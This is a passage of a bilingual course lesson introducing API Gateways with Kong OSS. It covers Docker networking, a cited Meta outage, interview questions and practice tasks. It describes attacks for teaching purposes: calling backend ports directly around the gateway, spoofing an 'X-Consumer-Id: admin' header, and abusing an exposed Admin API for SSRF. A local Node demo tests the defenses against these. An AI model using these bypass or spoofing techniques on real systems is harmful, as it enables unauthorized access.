<p>Start <code>node chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</code> in one terminal, then run <code>docker compose up</code> in a second terminal. Notice two important networking details: (1) inside the container, <code>KONG_ADMIN_LISTEN: "0.0.0.0:8001"</code> is required so Docker&#39;s port-forwarding can reach Kong (if Kong listened only on the container&#39;s <code>127.0.0.1</code>, the published port on the host would not connect), while the host publish rule <code>"127.0.0.1:8001:8001"</code> is what blocks outside machines from reaching the Admin API; (2) <code>extra_hosts: ["host.docker.internal:host-gateway"]</code> lets Linux resolve <code>host.docker.internal</code>, and on Linux you must run <code>backends.mjs</code> bound to an address reachable from the container rather than <code>127.0.0.1</code> (for example the Docker bridge IP such as <code>BIND_HOST=172.17.0.1</code>, or <code>BIND_HOST=0.0.0.0</code> protected by host firewall rules blocking ports 21401–21402 from outside). Once both are up, testing with <code>curl -i http://127.0.0.1:8000/api/labs/rooms</code> without a key returns <code>401 Unauthorized</code>; adding <code>-H "x-api-key: key-student-01"</code> returns <code>200 OK</code> along with <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code>, <code>X-RateLimit-Limit-Minute</code> and <code>X-Request-Id</code> headers; and the fourth request within a minute returns <code>429 Too Many Requests</code> with a <code>Retry-After</code> header. <em>Header difference vs. the mini demo:</em> our Node demo put <code>student-01</code> in <code>X-Consumer-Id</code> for brevity, whereas real Kong sets <code>X-Consumer-ID</code> to the consumer&#39;s internal UUID and places the username (<code>student-01</code>) in <code>X-Consumer-Username</code> — so upstream services behind Kong should read <code>X-Consumer-Username</code> whenever they need the consumer&#39;s name. <em>Version note:</em> the official site <code>developer.konghq.com</code> documents newer licensed Kong Gateway releases (up to 3.17 as of 21/12/2026), so some features you read there — such as <code>openid-connect</code>, <code>rate-limiting-advanced</code>, <code>proxy-cache-advanced</code>, <code>canary</code> and <code>mtls-auth</code> — belong to paid editions and are NOT in open-source <code>kong:3.9</code>. Whenever a chapter reaches one of those topics (for example canary in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-2-canary">Lesson 6.2</a>), we show the pure open-source approach (such as upstream target <code>weight</code>) and label paid plugins explicitly.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — stuffing business logic into the API Gateway (or putting a gateway in front of a tiny monolith).</strong> Teams new to gateways often get excited and start coding SQL lookups, order calculations or complex JSON merges inside gateway scripts. That turns the gateway into a brittle, hard-to-test "distributed monolith" that every team is terrified to deploy. Keep the gateway strictly for <em>cross-cutting traffic policies</em> (routing, auth, quotas, cache, CORS, telemetry), and keep business rules inside your services.</p></div>

<h3>When the front door breaks — real outage and attacker angles</h3>
<p>Because every external request passes through the gateway, two risks stand out above everything else: <strong>a single bad config can take down every service at once</strong>, and <strong>any gap around the door lets attackers bypass all your policies</strong>.</p>
<p><strong>Real-world edge config outage — Meta (04/10/2021):</strong> according to Meta&#39;s own engineering postmortem (<em>"More details about the October 4 outage"</em>, 05/10/2021), a routine maintenance command accidentally severed connections across Meta&#39;s backbone network; an audit tool had a bug that failed to stop the command, causing Meta&#39;s DNS servers to automatically withdraw their BGP route advertisements. The lesson applies directly to your API Gateway (which we dissect in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">Lesson 8.1</a>): even with redundant servers, <strong>one unchecked configuration change pushed globally to the front door can make healthy backends unreachable</strong>. That is why gateway configs belong in Git, pass automated validation and staging smoke tests, and roll out cautiously.</p>

<p><strong>Attacker angle 1 — Gateway Bypass &amp; identity header spoofing:</strong> look back at <code>BYPASS =&gt; HTTP 200</code> in our first demo. The attacker ignored port <code>21400</code> completely and called port <code>21402</code> directly — skipping API key checks, rate limiting and access logs! Worse yet, if a service blindly trusts an incoming <code>X-Consumer-Id</code> header without the gateway stripping client-supplied values, an attacker calling through the gateway can send <code>X-Consumer-Id: admin</code> to escalate privileges.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Attack 1</span><span class="lz-t">Direct back-door call</span><span class="lz-d">Attacker scans internal port <code>21402</code> directly, bypassing gateway auth (401) and rate limit (429).</span></div>
  <div class="lz-step"><span class="lz-k">Attack 2</span><span class="lz-t">Header spoofing</span><span class="lz-d">Attacker sends <code>X-Consumer-Id: admin</code> through the gateway hoping the backend trusts it.</span></div>
  <div class="lz-step"><span class="lz-k">Defense 1</span><span class="lz-t">Private network + hop trust</span><span class="lz-d">Never publish backend ports publicly; bind services to a private Docker network and require mTLS (mutual TLS — both sides present certificates) or an internal hop secret.</span></div>
  <div class="lz-step"><span class="lz-k">Defense 2</span><span class="lz-t">Overwrite identity headers</span><span class="lz-d">Gateway strips any client-supplied identity header and sets <code>X-Consumer-Id</code> strictly from the verified key/JWT.</span></div>
</div>

<p>Let us verify both defenses with a second runnable script, <code>chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</span>
import http from 'node:http';

const PORT_GW = 21405;
const PORT_SVC = 21406;
const INTERNAL_SECRET = 'internal-gw-hop-secret-demo';

<span class="tok-comment">// Backend ONLY accepts traffic carrying the internal hop secret</span>
<span class="tok-comment">// (in production: private Docker network with no published ports + firewall/mTLS)</span>
const bookingService = http.createServer((req, res) =&gt; {
  if (req.headers['x-gateway-secret'] !== INTERNAL_SECRET) {
    res.writeHead(403, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Direct access denied: must come via gateway' }));
    return;
  }
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    ok: true,
    trustedConsumer: req.headers['x-consumer-id'],
    spoofAttemptSeenByService: req.headers['x-consumer-id'] === 'admin',
  }));
});

<span class="tok-comment">// Gateway verifies API key and OVERWRITES any client-supplied X-Consumer-Id</span>
const gateway = http.createServer(async (req, res) =&gt; {
  if (req.headers['x-api-key'] !== 'key-student-01') {
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Unauthorized' }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_SVC}/bookings&#96;, {
    headers: {
      'x-gateway-secret': INTERNAL_SECRET,
      'x-consumer-id': 'student-01', <span class="tok-comment">// overwrites any spoofed client header</span>
    },
  });
  res.writeHead(upstream.status, { 'Content-Type': 'application/json' });
  res.end(await upstream.text());
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; process.exit(1), 15_000);
guard.unref();

try {
  await Promise.all([listen(bookingService, PORT_SVC), listen(gateway, PORT_GW)]);

  const direct = await fetch(&#96;http://127.0.0.1:&#36;{PORT_SVC}/bookings&#96;);
  console.log(&#96;1. Goi thang service (bo qua gateway) =&gt; HTTP &#36;{direct.status} &#36;{await direct.text()}&#96;);

  const spoof = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/bookings&#96;, {
    headers: { 'x-api-key': 'key-student-01', 'x-consumer-id': 'admin' },
  });
  console.log(&#96;2. Gia mao X-Consumer-Id: admin qua gateway =&gt; HTTP &#36;{spoof.status} &#36;{await spoof.text()}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(gateway), close(bookingService)]);
}</code></pre>
<div class="out">1. Goi thang service (bo qua gateway) =&gt; HTTP 403 {"error":"Direct access denied: must come via gateway"}
2. Gia mao X-Consumer-Id: admin qua gateway =&gt; HTTP 200 {"ok":true,"trustedConsumer":"student-01","spoofAttemptSeenByService":false}</div>

<p><strong>Attacker angle 2 — Exposed Admin API:</strong> Kong&#39;s default proxy listens on ports <code>8000</code> (HTTP) and <code>8443</code> (HTTPS), while its <strong>Admin API</strong> listens on <code>8001</code>/<code>8444</code> — bound strictly to <code>127.0.0.1</code> by default. If someone sets <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> and publishes port <code>8001:8001</code> to all host interfaces (instead of restricting it to <code>127.0.0.1:8001:8001</code>) without protection, anyone on Earth can disable your auth plugins, mint API keys, or point routes at internal cloud metadata IPs — an <strong>SSRF</strong> attack (<em>Server-Side Request Forgery</em>: tricking the server into calling internal addresses on the attacker&#39;s behalf). We harden Admin API and network boundaries thoroughly in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-2-tan-cong">Lesson 8.2</a> and <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-3-bao-mat-admin">Lesson 8.3</a>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — assuming that putting a gateway in front automatically secures the backend behind it.</strong> If your Docker Compose publishes both Kong on <code>8000</code> and your Spring Boot service on <code>8080:8080</code> on a public VPS, anyone can hit <code>:8080</code> directly and ignore every rule you configured in Kong. Keep upstream services on a private network without public host port bindings, verify hop trust, and always strip untrusted identity headers at the gateway.</p></div>

<h3>What you will build, prerequisites and the course map</h3>
<p>By the end of this course you will be able to:</p>
<ul>
  <li>Explain API Gateways in plain language and defend when a system should <strong>not</strong> adopt one.</li>
  <li>Run Kong OSS <code>kong:3.9</code> with Docker Compose in DB-less mode, declare services, routes and upstreams in Git.</li>
  <li>Configure authentication (API key, JWT, OAuth2), distributed rate limiting with Redis, response caching and centralized CORS at the gateway.</li>
  <li>Capture centralized access logs, Prometheus/Grafana latency dashboards, correlation IDs, API versioning and canary rollouts.</li>
  <li>Compare Kong, plain Nginx, AWS API Gateway, Apigee and Spring Cloud Gateway — and answer gateway &amp; rate-limiter questions cleanly in System Design interviews.</li>
</ul>
<p><strong>Roles that test these skills:</strong> <strong>Backend Developer</strong> (Node.js / Spring Boot), <strong>Platform Engineer</strong> and <strong>DevOps Engineer</strong> — closely matching internships and junior roles at many product and outsourcing companies whose multi-service backends sit behind Kong, Nginx or AWS API Gateway.</p>

<p><strong>Prerequisites and related courses on the platform:</strong></p>
<table>
  <thead>
    <tr><th>Stage</th><th>Courses &amp; roadmaps</th><th>Why it connects</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Recommended before</strong></td><td><a href="/courses/api-design">API Design</a> · <a href="/courses/nginx">Nginx</a> · <a href="/courses/authentication">Authentication</a> · <a href="/courses/docker">Docker</a></td><td>HTTP status codes, reverse proxy basics, JWT/OAuth concepts and running containers with Compose. (Plus <a href="/courses/nodejs">Node.js</a> or <a href="/courses/spring-boot">Spring Boot</a> for backend services.)</td></tr>
    <tr><td><strong>Good to study alongside</strong></td><td><a href="/courses/redis">Redis</a> · <a href="/courses/observability-monitoring">Observability</a> · <a href="/courses/log-tu-a-den-z">Logs A–Z</a> · <a href="/courses/system-design">System Design</a></td><td>Shared rate-limit counters in Redis (Ch 3), gateway access logs &amp; tracing (Ch 5), and rate-limiter interview design (<a href="/courses/system-design/learn?lessonSlug=sysd-5-4-dat-dau">System Design 5.4</a>).</td></tr>
    <tr><td><strong>Next after this course</strong></td><td><a href="/courses/kubernetes">Kubernetes</a> · <a href="/courses/software-architecture">Software Architecture</a> · <a href="/courses/ddos-protection">DDoS Protection</a> · <a href="/courses/distributed-systems">Distributed Systems</a></td><td>Ingress &amp; Gateway API in clusters, BFF/service mesh architecture, edge WAF/DDoS defense, and distributed fault tolerance (these four courses are in progress on the site — check back as they expand).</td></tr>
    <tr><td><strong>Learning roadmaps</strong></td><td><a href="/roadmap/backend">Backend</a> · <a href="/roadmap/system-design">System Design</a> · <a href="/roadmap/devops">DevOps</a></td><td>See where the gateway layer sits inside the end-to-end engineer path.</td></tr>
  </tbody>
</table>

<p><strong>Course map &amp; capstone project — "LabFlow Front Door":</strong> every chapter ends with a hands-on lab that adds one real capability to a single ongoing gateway project. The default project is <strong>LabFlow Front Door</strong>: one Kong gateway standing in front of three services — a lab-rooms service (Node.js), a booking service (Spring Boot) and a notification service. (For your own LabFlow AI project, each milestone will give you clear requirements, acceptance checks and hints rather than spoon-feeding a full solution so the architecture truly belongs to you.)</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">0</span><div class="lz-nbody"><div class="lz-ntitle">Section 0 — Why a gateway exists &amp; Kong setup</div><div class="lz-nsub">Everyday mental model, when NOT to use one, 4-way comparison (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1</a>), Kong Docker Compose (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">0.2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Ch 1 — Routing, upstreams &amp; GitOps (Milestone 1)</div><div class="lz-nsub">Services, routes, load balancing, health checks, declarative YAML &amp; decK (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">1.1</a>–1.4).</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Ch 2 — Auth &amp; access control (Milestone 2)</div><div class="lz-nsub">API keys, JWT verification at the door, OAuth2/OIDC roles, ACLs and locking upstreams (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-1-key-auth">2.1</a>–2.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Ch 3 — Rate limiting &amp; quotas (Milestone 3)</div><div class="lz-nsub">Four algorithms, multi-node Redis counters, Free/Pro plans, size &amp; abuse limits (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-1-thuat-toan">3.1</a>–3.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Ch 4 — Transform, cache, CORS &amp; BFF (Milestone 4)</div><div class="lz-nsub">Request/response transforms, <code>proxy-cache</code>, single-place CORS, timeouts and BFF aggregation (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-1-bien-doi">4.1</a>–4.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Ch 5 — Observability at the door (Milestone 5)</div><div class="lz-nsub">Structured logs without token leaks, Prometheus/Grafana p95 dashboards, tracing &amp; alerts (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-1-log">5.1</a>–5.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Ch 6 — Versioning &amp; safe releases (Milestone 6)</div><div class="lz-nsub">API versioning, weighted canary &amp; rollback, retries and passive health-check circuit breaking (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-1-versioning">6.1</a>–6.4).</div></div></div>
  <div class="lz-node"><span class="lz-badge">7–9</span><div class="lz-nbody"><div class="lz-ntitle">Ch 7–9 — Tool choice, security, interviews &amp; Capstone</div><div class="lz-nsub">Kong vs Nginx/AWS/Apigee (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-4-bang-chon">7.4</a>), outages &amp; hardening (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">8.1</a>–8.3), interviews (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-1-phong-van">9.1</a>) &amp; production <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-2-capstone">Capstone 9.2</a>.</div></div></div>
</div>

<p><strong>Pick your ongoing project track (4 suggested variants + your own idea):</strong></p>
<ul>
  <li><strong>Default — LabFlow Front Door:</strong> Kong in front of a Lab Rooms service (Node.js), a Bookings service (Spring Boot) and a Notification service.</li>
  <li><strong>Variant 1 — Tiered Public Weather / Exchange-Rate API:</strong> Free and Pro API keys, strict per-plan rate limits, response caching and usage dashboard.</li>
  <li><strong>Variant 2 — Event Ticketing / Homestay Booking Gateway:</strong> Catalog, Reservation and Payment-stub services behind one gateway with JWT auth and canary rollout for search v2.</li>
  <li><strong>Variant 3 — Mobile + Web BFF Gateway for a Study Platform:</strong> Separate web and mobile routes, CORS on web only, response caching for public lessons and correlation ID tracing.</li>
  <li><strong>Variant 4 — Mini E-Commerce Gateway:</strong> Product, Cart and Order services with strict payload size limits, per-consumer quotas and zero direct port exposure.</li>
  <li><strong>Variant 5 — Your own choice:</strong> Pick any 2–3 service backend you are building for team project, a side project or internship prep and apply every chapter&#39;s milestone to it.</li>
</ul>
<div class="callout ok"><p><strong>Action today:</strong> write down and <strong>register your capstone project topic</strong> (name + your 2–3 backend services) before moving to the next lesson, so every lab from Chapter 1 to Chapter 9 plugs straight into one portfolio-ready repository.</p></div>

<h3>How companies run gateways in production</h3>
<ul>
  <li><strong>Gateway config lives in Git, never in ad-hoc clicks:</strong> teams store declarative YAML (<code>kong.yml</code> / <code>decK</code>) in version control, run automated lint/diff checks in CI, and require pull-request review before merging.</li>
  <li><strong>Staging before production:</strong> every route, regex or rate-limit change is tested against staging traffic first so a typo cannot wipe out all production routes at once.</li>
  <li><strong>Admin API is never exposed to the public Internet:</strong> on Kong OSS (<code>kong:3.9</code>), bind it only to <code>127.0.0.1</code> or an isolated management network behind a VPN/firewall (Admin API RBAC is an Enterprise-only paid feature).</li>
  <li><strong>One consumer and revocable key per client:</strong> never share one global API key across partners; when one key leaks, you revoke that single key without breaking anyone else.</li>
  <li><strong>Route-level SLIs (p95 latency and 5xx rate):</strong> alerts fire per upstream service so on-call engineers tell within seconds whether the gateway or one specific backend is failing.</li>
  <li><strong>Pre-written rollback criteria for canaries:</strong> before shifting even 5% of traffic to v2, the team agrees on exact error-rate or latency thresholds that trigger an immediate weight reset to 0%.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>[Intern / Fresher] "How is an API Gateway different from a Reverse Proxy and a Load Balancer — and when would you NOT use an API Gateway?"</strong>
    <br /><em>Model answer:</em> A reverse proxy forwards HTTP and hides backend servers; a load balancer spreads requests across identical replicas of one service; an API Gateway is a reverse proxy plus API-layer policies (routing across many distinct services, auth, rate limiting, caching, CORS, observability). I would skip a dedicated gateway for a small single-monolith app where plain Nginx and framework middleware are simpler and cheaper to operate.
    <br /><em>Follow-up "why":</em> "If cuongthai.com has one Express backend behind Nginx, what concrete pain would tell you it is time to introduce Kong?"
    <br /><em>Common mistake:</em> Saying "every modern backend needs an API Gateway" without weighing operational overhead and extra latency.</li>
  <li><strong>[Intern / Fresher → 1 year] "Why verify API keys or JWTs at the gateway instead of inside each microservice, and how do you stop attackers from bypassing the gateway?"</strong>
    <br /><em>Model answer:</em> Checking auth once at the door eliminates duplicated security code across Node.js/Java services and blocks invalid traffic before it consumes backend CPU or DB connections. To prevent bypass, backend services must NOT expose public ports — they sit on a private network and verify hop trust (firewall rules, internal secret or mTLS — where both sides present certificates).
    <br /><em>Follow-up "why":</em> "After the gateway verifies a token and forwards <code>X-Consumer-Id</code>, what stops a client from sending their own fake <code>X-Consumer-Id: admin</code> header?"
    <br /><em>Common mistake:</em> Forgetting that the gateway must strip/overwrite untrusted client identity headers before forwarding.</li>
  <li><strong>[1–2 years · System Design] "Design a rate limiter at the API Gateway when you run three gateway nodes behind a load balancer."</strong>
    <br /><em>Model answer:</em> Local in-memory counters break across three nodes because a user&#39;s requests split across nodes and exceed the true quota. Put shared counters in Redis (using atomic operations or Lua scripts for token bucket / sliding window), return <code>429 Too Many Requests</code> with <code>Retry-After</code> and <code>RateLimit-*</code> headers, and decide explicitly whether to <strong>fail-open</strong> (let traffic pass when the counter store fails) or <strong>fail-closed</strong> (block requests when the counter store fails) if Redis goes down.
    <br /><em>Follow-up "why":</em> "For a login endpoint versus a public catalog endpoint, would you choose fail-open or fail-closed when Redis is unreachable?"
    <br /><em>Common mistake:</em> Describing only fixed-window in-memory maps and ignoring multi-node race conditions or Redis failures.</li>
  <li><strong>[3+ years · Senior / Platform] "The API Gateway is a Single Point of Failure. How do you make it highly available, and how do you choose between Kong, Nginx, AWS API Gateway and Apigee?"</strong>
    <br /><em>Model answer:</em> Run multiple stateless gateway nodes (e.g., Kong DB-less) behind a redundant load balancer across availability zones, keep config in Git with automated staging checks to prevent global config outages, and monitor per-route 5xx/p95. Choose plain Nginx for a simple monolith, Kong OSS for self-hosted multi-service flexibility without cloud lock-in, AWS API Gateway for serverless/AWS-native scale-to-zero, and Apigee for enterprise API governance/monetization.
    <br /><em>Follow-up "why":</em> "Running three gateway nodes protects against hardware failure — why does it NOT protect against a bad declarative config push?"
    <br /><em>Common mistake:</em> Comparing tools only by popularity while ignoring team skills, request-volume cost and vendor lock-in.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Save and run <code>node chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code>. Inspect the final line <code>labs-node hits=2, bookings-spring hits=2</code> and write down in one sentence why <code>REQ 1</code> (401) and <code>REQ 5</code> (429) did NOT increase <code>hits</code>.</li>
<li>Open <code>chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code>, add a second consumer in <code>API_KEYS</code> (for example <code>key-pro-02</code> with <code>consumer: &#39;partner-pro&#39;</code> and <code>limit: 5</code>), and add four <code>call()</code> lines using that key to verify both consumers get independent quotas.</li>
<li>Run <code>node chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</code>. Observe HTTP <code>403</code> on the direct call and <code>spoofAttemptSeenByService: false</code> on the spoofed <code>x-consumer-id: admin</code> request, then temporarily delete the <code>INTERNAL_SECRET</code> check to see the bypass reopen (and restore it right after).</li>
<li>Write a 5-line note registering your capstone project topic (LabFlow Front Door or one of the 4 variants) naming your 2–3 upstream services and the first route prefix each service will own.</li>
</ol>
<p><strong>Done when:</strong> both Node scripts exit cleanly with code 0, your second consumer passes 4 requests without hitting 429 while <code>key-student-01</code> still hits 429 on request 4, <code>02-block-bypass.mjs</code> prints <code>HTTP 403</code> and <code>spoofAttemptSeenByService: false</code>, and your capstone topic note is saved.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">API Gateway</span><span class="v">A single front-door server in front of multiple backend services that handles routing, auth, rate limiting, caching, CORS and observability in one place.</span></div>
  <div class="kv"><span class="k">Reverse Proxy</span><span class="v">An intermediary server that receives client requests and forwards them to internal servers, hiding backend topology and terminating TLS.</span></div>
  <div class="kv"><span class="k">Load Balancer</span><span class="v">A component that distributes incoming traffic across multiple identical replicas of the same service and removes unhealthy ones.</span></div>
  <div class="kv"><span class="k">Service Mesh</span><span class="v">An infrastructure layer (typically sidecar proxies like Istio/Linkerd) managing internal service-to-service communication (east-west traffic).</span></div>
  <div class="kv"><span class="k">Upstream / Service</span><span class="v">The real backend application (Node.js, Spring Boot, etc.) behind the gateway that executes business logic.</span></div>
  <div class="kv"><span class="k">Route &amp; strip_path</span><span class="v">Matching rules (path, host, method) mapping a request to a service; <code>strip_path: true</code> removes the matched prefix before forwarding upstream.</span></div>
  <div class="kv"><span class="k">Consumer &amp; Rate Limiting</span><span class="v">An identified API caller (app, user or partner) whose request frequency is capped — returning HTTP <code>429</code> and <code>Retry-After</code> when exceeded.</span></div>
  <div class="kv"><span class="k">CORS (Cross-Origin Resource Sharing)</span><span class="v">The browser rule that only lets a web page at one address read responses from an API at another address when the server allows it via response headers (<a href="/courses/api-design/learn?lessonSlug=api-6-4-cors">API Design 6.4</a>).</span></div>
  <div class="kv"><span class="k">Gateway Bypass &amp; SPOF</span><span class="v">Calling an upstream directly around the gateway (security hole), and relying on a single unbacked gateway node (Single Point of Failure).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>An API Gateway is the reception desk of a multi-service backend: one public address, cross-cutting policies enforced once, clean requests routed to the right service.</li>
  <li>It is a reverse proxy plus API-layer jobs — distinct from a load balancer (replicas of one service) and a service mesh (internal service-to-service traffic).</li>
  <li>Do not add a gateway blindly: a single small monolith (like cuongthai.com&#39;s web backend today) is better served by plain Nginx until multi-service or API-plan needs appear.</li>
  <li>The live Node mini gateway proved that auth (401) and rate limits (429) stop bad traffic before it touches backends — and that leaving backend ports open lets attackers bypass everything.</li>
  <li>Kong OSS (<code>kong:3.9</code>) in DB-less mode declares services, routes, consumers and OSS plugins in a single Git-tracked <code>kong.yml</code> file (while keeping Admin API off the public Internet).</li>
  <li>Pick and register your capstone topic today ("LabFlow Front Door" or a variant) so every chapter&#39;s lab builds into one production-style gateway.</li>
</ul>

<h3>📚 Complete references</h3>
<p>Recommended books (print/e-book references): <strong>Building Microservices</strong> (Sam Newman, 2nd ed.) — API Gateway &amp; BFF architecture chapters; <strong>System Design Interview — An Insider&#39;s Guide</strong> (Alex Xu) — Design a Rate Limiter chapter.</p>
<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway Documentation</span><span class="lc-sub">Official reference for Kong architecture, services, routes, upstreams and plugins (note: covers newer licensed releases alongside OSS features).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong DB-less &amp; Declarative Configuration</span><span class="lc-sub">How Kong runs without a database using <code>kong.yml</code> (<code>_format_version: "3.0"</code>) for GitOps workflows.</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/deck/" target="_blank" rel="noopener">
  <span class="lc-ico">🛠️</span>
  <span class="lc-body"><span class="lc-title">decK — Declarative Configuration CLI for Kong</span><span class="lc-sub">Diff, validate and sync Kong configuration from Git in CI pipelines.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Pattern: API Gateway / Backends for Frontends</span><span class="lc-sub">Chris Richardson&#39;s canonical breakdown of the API Gateway and BFF patterns, benefits and drawbacks.</span></span>
</a>
<a class="link-card" href="https://docs.aws.amazon.com/apigateway/latest/developerguide/welcome.html" target="_blank" rel="noopener">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">AWS API Gateway Developer Guide</span><span class="lc-sub">Official documentation for managed HTTP and REST APIs on Amazon Web Services.</span></span>
</a>
<a class="link-card" href="https://docs.cloud.google.com/apigee/docs" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Google Cloud Apigee Documentation</span><span class="lc-sub">Enterprise API management platform docs covering proxies, analytics and API products.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-cloud-gateway/reference/" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Cloud Gateway Reference</span><span class="lc-sub">Official docs for building a gateway inside the Spring Boot / Java stack (WebFlux and WebMvc starters).</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6585 — Additional HTTP Status Codes</span><span class="lc-sub">The April 2012 standard that defined <code>429 Too Many Requests</code> used by every rate-limiting gateway.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">The industry list of top API risks — authentication, resource consumption and inventory gaps your gateway helps defend.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — More details about the October 4, 2021 outage</span><span class="lc-sub">Official postmortem showing how a single unchecked network configuration change cut off access globally.</span></span>
</a>
<p class="note-ct"><strong>Next:</strong> <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Start here (2/2)</a> — when you truly need an API gateway, when it is wasted complexity, and how to pace your study through all nine chapters.</p>
</div>

<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bắt đầu tại đây (1/2) · Bức tranh lớn</span>
<h2>Một cửa vào cho cả hệ thống backend: API Gateway thật ra làm gì — và khi nào bạn nên bỏ qua nó</h2>
<p class="lead">Khi backend lớn dần từ một máy chủ duy nhất thành nhiều dịch vụ tách rời — ví dụ một service phòng lab viết bằng Node.js, một service đặt lịch viết bằng Spring Boot và một service gửi thông báo — phía client đột nhiên phải nhớ nhiều địa chỉ khác nhau, còn từng service lại phải tự chép đi chép lại cùng một đoạn mã kiểm tra đăng nhập, giới hạn lượt gọi và ghi log. <strong>API Gateway</strong> (cổng API) đặt một quầy lễ tân chung đứng trước tất cả. Trong bài mở đầu này, bạn sẽ hiểu API Gateway bằng hình ảnh đời thường, phân biệt rạch ròi nó với reverse proxy, load balancer và service mesh, tự tay chạy một gateway mini bằng Node.js (kèm cấu hình Kong 3.9 tương đương), thấy tận mắt kẻ xấu vượt cổng ra sao, và chọn dự án xuyên suốt đi theo mình tới cuối khoá.</p>
<p>Bài này và <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Bắt đầu tại đây (2/2)</a> là cửa vào của cả khoá học. Bài này giải thích bản chất, lịch sử, so sánh công cụ, chạy thử cơ chế thật, góc bảo mật và bản đồ khoá học; bài kế tiếp đi thẳng vào câu hỏi "khi nào thật sự cần gateway, khi nào lắp vào chỉ tổ rước nợ" cùng nhịp học từng tuần.</p>

<h3>API Gateway là gì — quầy lễ tân của toà nhà nhiều công ty</h3>
